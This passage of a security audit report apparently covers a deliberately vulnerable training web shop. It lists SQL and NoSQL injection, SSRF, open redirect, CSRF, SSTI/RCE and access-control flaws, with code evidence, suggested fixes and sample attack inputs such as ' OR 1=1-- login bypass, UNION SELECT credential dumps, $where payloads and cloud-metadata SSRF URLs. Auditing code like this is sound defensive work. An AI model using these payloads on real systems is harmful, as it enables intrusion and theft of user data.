- **Explanation**: A user-supplied YAML file is fully expanded (billion-laughs style alias bombing) before any size/complexity limit. The 2-second `vm` timeout mitigates full hangs, but expansion of a small upload into gigabytes of in-memory strings exhausts server memory/CPU, degrading or crashing the service (acknowledged by the `yamlBombChallenge` handling on lines 119-124, which returns HTTP 503). Repeated uploads enable a persistent denial-of-service vector.

## routes/imageCaptcha.ts

### [HIGH] CAPTCHA verification bypass via missing-captcha check and answer disclosure
- **File**: `routes/imageCaptcha.ts:52` (and `:31`)
- **CWE**: CWE-287 / CWE-804 (Improper Authentication / Guessable CAPTCHA)
- **Evidence**:
```
if (!captchas[0] || req.body.answer === captchas[0].answer) {
  next()
}
```
and:
```
const imageCaptcha = {
  image: captcha.data,
  answer: captcha.text,
  UserId: user.data.id
}
...
res.json(imageCaptcha)
```
- **Explanation**: Two concrete bypasses exist. (1) The boolean logic uses `||`: if no captcha exists for the user in the last 5 minutes (`captchas[0]` is undefined), verification passes and `next()` is called, so an attacker simply never requests a captcha (or waits 5 minutes) to skip the check entirely. Additionally, unauthenticated requests yield `UserId === undefined` and still find no captcha, passing verification without any authentication. (2) Even if the logic were fixed, the endpoint at line 31 returns the plaintext `answer` alongside the SVG image, so any client can read the correct answer programmatically, making the CAPTCHA ineffective against automated abuse (e.g., spam/feedback/2FA-style flows protected by it).

### [LOW] CAPTCHA verification endpoint does not require authentication
- **File**: `routes/imageCaptcha.ts:40-41`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
const user = security.authenticatedUsers.from(req)
const UserId = user ? user.data ? user.data.id : undefined : undefined
```
- **Explanation**: Unlike the captcha creation endpoint, which rejects unauthenticated users, the verification middleware accepts requests without a valid session (`UserId` silently becomes `undefined`). Combined with the missing-captcha bypass above, unauthenticated attackers can traverse this middleware without any challenge.

## routes/login.ts

### [CRITICAL] SQL Injection in login query
- **File**: `routes/login.ts:34`
- **CWE**: CWE-89
- **Evidence**:
```ts
models.sequelize.query(`SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || ''}' AND deletedAt IS NULL`, { model: UserModel, plain: true })
```
(Note: verbatim from source: `models.sequelize.query(\`SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || '')}' AND deletedAt IS NULL\`, ...)`)
- **Explanation**: `req.body.email` is interpolated directly into a raw SQL string with no parameterization. An attacker can supply `email = "' OR deletedAt IS NULL--"` or `' OR 1=1--` in the login body to bypass authentication entirely (password clause neutralized), returning the first user (typically the admin) and receiving a valid JWT session token via `afterLogin`. It also enables UNION-based injection to exfiltrate arbitrary database contents (e.g., password hashes, other users' data) and, depending on the database, stacked queries. The injection also bypasses the `deletedAt IS NULL` soft-delete check, permitting login as deleted accounts (ghost accounts). Fix by using bind parameters: `sequelize.query('... email = :email AND password = :password ...', { replacements: { email, password } })`.

## routes/metrics.ts

### [HIGH] Unauthenticated metrics endpoint leaks sensitive application and user data
- **File**: `routes/metrics.ts:84-94`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
export function serveMetrics () {
  return async (req: Request, res: Response, next: NextFunction) => {
    ...
    res.set('Content-Type', register.contentType)
    res.end(await register.metrics())
  }
}
```
- **Explanation**: The `serveMetrics` handler performs no authentication or authorization check, yet the Prometheus registry it serves contains security-sensitive data populated by `observeMetrics()` (lines 96-223): total user counts broken down by role (`userMetrics`, `userTotalMetrics`), the aggregate balance of all users' digital wallets (`walletMetrics`), order/review/complaint counts, cheat-detection scores, and per-challenge solve status by difficulty/category. Any attacker who can reach the endpoint (e.g., `/metrics`) can harvest this business and security intelligence — e.g., total wallet balances to gauge the value of targeting the system, user counts for social-engineering, and challenge-solving progress to guide attacks on the application. Metrics endpoints should be bound to an internal interface or protected by auth; here they are served to any requester.

## routes/profileImageUrlUpload.ts

### [HIGH] Server-Side Request Forgery (SSRF) via user-controlled `imageUrl`
- **File**: `routes/profileImageUrlUpload.ts:24`
- **CWE**: CWE-918
- **Evidence**:
```
const url = req.body.imageUrl
...
const response = await fetch(url)
```
- **Explanation**: The server fetches an arbitrary URL supplied in the request body with no scheme, host, or IP allowlist. An attacker can target internal services (e.g., `http://localhost:3000/#/score-board`, cloud metadata endpoints like `http://169.254.169.254/latest/meta-data/`, internal admin APIs) and the response body is even written to a publicly served file (`frontend/dist/frontend/assets/public/images/uploads/<id>.<ext>`), allowing exfiltration of internal responses. The code itself acknowledges this "abused_ssrf_bug" challenge flag (line 20), confirming the fetch target is attacker-controlled. Impact: access to internal-only resources, potential credential/metadata theft, and internal port scanning.

### [MEDIUM] Arbitrary URL stored as profile image enabling stored content injection
- **File**: `routes/profileImageUrlUpload.ts:36`
- **CWE**: CWE-79
- **Evidence**:
```
await user?.update({ profileImage: url })
```
- **Explanation**: On fetch failure, the raw attacker-supplied string is persisted as `profileImage` without any validation or sanitization. Depending on how the frontend renders `profileImage` (e.g., via `innerHTML`/`src` interpolation), a `data:image/svg+xml,...` URL or crafted value can lead to stored XSS or unwanted cross-origin content loading for every user viewing the profile. No scheme allowlist is applied before persistence.

## routes/redirect.ts

### [HIGH] Open redirect via weak allowlist prefix check
- **File**: `routes/redirect.ts:29`
- **CWE**: CWE-601
- **Evidence**:
```
for (const allowedUrl of security.redirectAllowlist) {
  unintended = unintended && !toUrl.startsWith(allowedUrl)
}
```
- **Explanation**: The allowlist validation relies on `startsWith`, which only checks that the target URL begins with an allowed string. An attacker can bypass it by crafting a URL that starts with an allowlisted host but points elsewhere, e.g. `https://known-allowed-host.attacker.com/` (attacker-controlled subdomain) or `https://allowed-host@evil.com/` (userinfo trick) or `https://allowed-host.evil.com`. Since `res.redirect(toUrl)` at line 18 then redirects the victim to the attacker-controlled site, this enables phishing attacks that appear to originate from the trusted application.

## routes/resetPassword.ts

### [LOW] Non-constant-time comparison of HMAC'd security answer enables timing side-channel
- **File**: `routes/resetPassword.ts:41`
- **CWE**: CWE-208
- **Evidence**:
```
if ((data != null) && security.hmac(answer) === data.answer) {
```
- **Explanation**: The HMAC of the submitted security answer is compared to the stored answer with the JavaScript `===` operator, which short-circuits on the first differing character. An attacker brute-forcing the security answer can measure response-time differences character-by-character to recover the answer faster than a blind guess, allowing account takeover via the password reset for any known email address. A constant-time comparison (e.g., `crypto.timingSafeEqual`) should be used.

## routes/search.ts

### [CRITICAL] SQL Injection in product search
- **File**: `routes/search.ts:23`
- **CWE**: CWE-89
- **Evidence**:
```
models.sequelize.query(`SELECT * FROM Products WHERE ((name LIKE '%${criteria}%' OR description LIKE '%${criteria}%') AND deletedAt IS NULL) ORDER BY name`)
```
- **Explanation**: The user-controlled query parameter `req.query.q` is interpolated directly into a raw SQL query without parameterization or sanitization. An attacker can inject arbitrary SQL, e.g. `?q=' UNION SELECT email, password, ... FROM Users--` to dump user credentials (the challenge logic at lines 26-44 explicitly confirms the Users table with emails and passwords is reachable via this injection), delete data, or exfiltrate the entire database.

## routes/showProductReviews.ts

### [HIGH] NoSQL Injection via `$where` JavaScript string concatenation
- **File**: `routes/showProductReviews.ts:36`
- **CWE**: CWE-943
- **Evidence**:
```
db.reviewsCollection.find({ $where: 'this.product == ' + id })
```
- **Explanation**: The `id` parameter comes from the request (`req.params.id`) and is concatenated directly into a `$where` clause, which is evaluated as arbitrary JavaScript on the MongoDB server. The "fix" on line 31 only truncates the string to 40 characters when the challenge is enabled (and otherwise converts to `Number`, which fails on strings) — it does not sanitize or parameterize the input. An attacker can supply a payload such as `this.product == 1; sleep(2000)` or `1 || true` to execute arbitrary server-side JavaScript, extract or manipulate review data beyond the intended product, or force server-side JS execution to cause a denial of service. The correct fix is to query with a typed value (`find({ product: id })`) or use `Number()`/`ObjectId` validation on all paths and never use `$where`.

## routes/trackOrder.ts

### [HIGH] NoSQL Injection via `$where` String Concatenation
- **File**: `routes/trackOrder.ts:18`
- **CWE**: CWE-943
- **Evidence**:
```
db.ordersCollection.find({ $where: `this.orderId === '${id}'` })
```
- **Explanation**: The user-controlled `req.params.id` is interpolated directly into a MongoDB `$where` JavaScript expression (only sanitized when the reflected-XSS challenge is disabled, and even then only when the challenge is off — an attacker controlling deployment/challenge state bypasses it; when the challenge is enabled, only a 60-char truncation applies). By sending a crafted `id` such as `' || true || ''` the query becomes `this.orderId === '' || true || ''`, matching all orders and dumping the entire orders collection. Arbitrary `$where` JS also enables blind boolean-based extraction of data (e.g., `' || this.shippingAddress === 'X`), leading to unauthorized access to other users' order data and information disclosure.

## routes/updateProductReviews.ts

### [HIGH] NoSQL Injection / Broken Access Control in Review Update
- **File**: `routes/updateProductReviews.ts:18`
- **CWE**: CWE-943 (and CWE-862 for the missing authorization check)
- **Evidence**:
```
const user = security.authenticatedUsers.from(req)
db.reviewsCollection.update(
  { _id: req.body.id },
  { $set: { message: req.body.message } },
  { multi: true }
)
```
- **Explanation**: The user-supplied `req.body.id` is passed directly as the MongoDB query filter without type validation or an ownership check. An attacker can send an operator object instead of an id (e.g. `{ "id": { "$regex": ".*" } }` or `{ "id": { "$ne": null } }`) to match arbitrary reviews. Combined with `{ multi: true }`, a single request overwrites the `message` of every review in the collection. Since the query never verifies the review's `author` matches the authenticated user, any authenticated user can forge/deface any other user's review (broken access control / insecure direct object reference).

## routes/updateUserProfile.ts

### [MEDIUM] CSRF: No CSRF token or strict Origin validation on profile update
- **File**: `routes/updateUserProfile.ts:38`
- **CWE**: CWE-352
- **Evidence**:
```
const savedUser = await user.update({ username: req.body.username })
```
- **Explanation**: The endpoint performs a state-changing update (username change) based solely on the session cookie (`req.cookies.token`), with no CSRF token and no Origin/Referer enforcement — the only Origin/Referer check in the code exists solely to *solve* the CSRF challenge, not to reject requests. A malicious site can submit a cross-site form POST with the victim's cookie (browsers send it, as `SameSite` enforcement is not relied upon and cookies set here have no `sameSite`/`secure` attributes at line 42: `res.cookie('token', updatedToken)`), changing the victim's username to attacker-chosen content. Note also `res.cookie('token', updatedToken)` sets the session cookie without `httpOnly`, `secure`, or `sameSite` flags, weakening session protection.

## routes/userProfile.ts

### [CRITICAL] SSTI/RCE via username eval and Pug template injection
- **File**: `routes/userProfile.ts:60-73`
- **CWE**: CWE-1336
- **Evidence**:
```
const code = username?.substring(2, username.length - 1)
...
username = eval(code) // eslint-disable-line no-eval
...
template = template.replace(/_username_/g, username)
...
const fn = pug.compile(template)
```
- **Explanation**: A username matching the `#{...}` pattern is `eval`'d server-side, allowing arbitrary JavaScript execution (full RCE) by any user who can set their username. Even without matching the regex, the raw username is string-injected into the Pug template before `pug.compile`, so injecting `#{process.exit(1)}` or `-(function(){...})()` into a username yields server-side template injection / RCE when the profile page is rendered.

### [MEDIUM] Reflected XSS via profileImage in CSP header
- **File**: `routes/userProfile.ts:91`
- **CWE**: CWE-79
- **Evidence**:
```
const CSP = `img-src 'self' ${user?.profileImage}; script-src 'self' 'unsafe-eval'`
```
- **Explanation**: `user.profileImage` is unsanitized and interpolated into the `Content-Security-Policy` header. A crafted profileImage containing a newline (HTTP response splitting) or CRLF/newline injection breaks the header, or a `profileImage` like `x; script-src 'unsafe-inline'` overrides the script policy, defeating the CSP and enabling stored XSS. The challenge logic itself (line 94) confirms this is a known exploitable weakness.

## server.ts

### [HIGH] Broken Access Control: PUT on Products endpoint unprotected
- **File**: `server.ts:398-400`
- **CWE**: CWE-284
- **Evidence**:
```
/* Products: Only GET is allowed in order to view products */ // vuln-code-snippet neutral-line changeProductChallenge
app.post('/api/Products', security.isAuthorized()) // vuln-code-snippet neutral-line changeProductChallenge
// app.put('/api/Products/:id', security.isAuthorized()) // vuln-code-snippet vuln-line changeProductChallenge
```
- **Explanation**: The authorization middleware for `PUT /api/Products/:id` is commented out. Since the finale REST resource for `Product` is registered without any route-level auth, any unauthenticated attacker can update product records (name, price, description) via `PUT /api/Products/:id`, enabling price manipulation and stored content injection into product fields.

### [HIGH] Rate limiter bypass via spoofable X-Forwarded-For header
- **File**: `server.ts:372-377`
- **CWE**: CWE-770 (with CWE-348 implication)
- **Evidence**:
```
app.enable('trust proxy')
app.use('/rest/user/reset-password', rateLimit({
  windowMs: 5 * 60 * 1000,
  max: 100,
  keyGenerator ({ headers, ip }: { headers: any, ip: any }) { return headers['X-Forwarded-For'] ?? ip }
}))
```
- **Explanation**: The rate-limit key is taken directly from the client-controllable `X-Forwarded-For` header. An attacker brute-forcing password resets can send a unique fake header value with each request, so the limiter never triggers and unlimited reset attempts (e.g. guessing/resetting other users' passwords) are possible.

### [MEDIUM] Permissive CORS: all origins allowed on all endpoints
- **File**: `server.ts:182-184`
- **CWE**: CWE-942
- **Evidence**:
```
/* Bludgeon solution for possible CORS problems: Allow everything! */
app.options('*', cors())
app.use(cors())
```
- **Explanation**: `cors()` with default options reflects any `Origin` and allows credentials-eligible cross-origin requests against the API. Any malicious website can issue cross-site requests (with the victim's session/JWT if applicable) and read responses, enabling cross-origin data theft of user data, baskets, etc.

### [MEDIUM] Unauthenticated directory listing exposes FTP files
- **File**: `server.ts:292-293`
- **CWE**: CWE-548
- **Evidence**:
```
app.use('/ftp', serveIndexMiddleware, serveIndex('ftp', { icons: true })) // vuln-code-snippet vuln-line directoryListingChallenge
app.use('/ftp(?!/quarantine)/:file', servePublicFiles()) // vuln-code-snippet vuln-line directoryListingChallenge
```
- **Explanation**: The `/ftp` directory is browsable and downloadable without authentication. Any attacker can enumerate and retrieve files in the FTP folder, which typically contains sensitive internal files (purchase orders, logs, etc.), leading to information disclosure.

### [MEDIUM] Unauthenticated access log disclosure via /support/logs
- **File**: `server.ts:304-306`
- **CWE**: CWE-548 / CWE-532
- **Evidence**:
```
app.use('/support/logs', serveIndexMiddleware, serveIndex('logs', { icons: true, view: 'details' })) // vuln-code-snippet vuln-line accessLogDisclosureChallenge
app.use('/support/logs/:file', serveLogFiles()) // vuln-code-snippet vuln-line accessLogDisclosureChallenge
```
- **Explanation**: Access logs (including `access.log` with full request logs) are browsable and downloadable by unauthenticated users. Logs can leak session tokens, internal IPs, user agents, and URLs of other users — useful for further attacks (e.g. session hijacking).

### [MEDIUM] Unauthenticated Prometheus metrics endpoint
- **File**: `server.ts:769`
- **CWE**: CWE-200
- **Evidence**:
```
app.get('/metrics', utils.asyncHandler(metrics.serveMetrics())) // vuln-code-snippet vuln-line exposedMetricsChallenge
```
- **Explanation**: The `/metrics` endpoint is registered before any authentication middleware and exposes detailed runtime metrics (request counts, file upload metrics, etc.) to anyone, aiding reconnaissance of application usage and internals.

### [LOW] Hardcoded weak cookie signing secret
- **File**: `server.ts:319`
- **CWE**: CWE-798 / CWE-321
- **Evidence**:
```
app.use(cookieParser('kekse'))
```
- **Explanation**: The cookie-parser signing secret is hardcoded (`'kekse'`, German for "cookies") in source. An attacker can forge signed cookies (e.g. the `language` cookie or any other signed value), since the secret is publicly known from the repository.
